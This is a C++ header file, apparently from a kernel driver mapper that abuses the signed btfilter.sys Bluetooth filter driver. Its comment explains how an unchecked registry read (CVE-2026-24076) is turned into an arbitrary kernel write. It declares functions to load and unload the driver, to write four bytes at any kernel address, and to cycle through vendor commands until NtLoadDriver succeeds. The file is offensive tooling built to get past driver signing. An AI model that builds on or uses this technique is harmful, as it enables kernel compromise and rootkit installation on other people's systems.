#pragma once
#include <cstdint>
#include <string>

/* btfilter.sys (Qualcomm Atheros BT filter, signed, CVE-2026-24076).
 *
 * The driver's registry read is the primitive: RtlQueryRegistryValues is called
 * with RTL_QUERY_REGISTRY_DIRECT into a dword in its device extension, and a
 * value longer than four bytes is copied there without a bounds check, so the
 * neighbouring Length/MaximumLength/Buffer fields of the UNICODE_STRING the
 * query builds can be rewritten from registry data.  Priming them and then
 * switching the value to REG_SZ turns one read into an arbitrary kernel write.
 *
 * Both of the driver's query paths are hard-coded to
 *
 *     \REGISTRY\Machine\System\CurrentControlSet\SERVICES\BtFilter\Parameters
 *
 * regardless of the service name the image is loaded under, so the values must
 * live under a key named "BtFilter" - not under our random service key. */
namespace btfilter
{
	bool load( );
	bool unload( );
	bool is_running( );

	/* Write four bytes at a kernel virtual address. */
	bool write_dword( uint64_t address, uint32_t value );

	/* The vendor command that reaches the enable path is build dependent; the
	 * mapper walks the candidates and keeps whichever one lets NtLoadDriver
	 * succeed. */
	size_t poke_count( );
	void select_poke( size_t index );

	std::wstring service_name( );
}
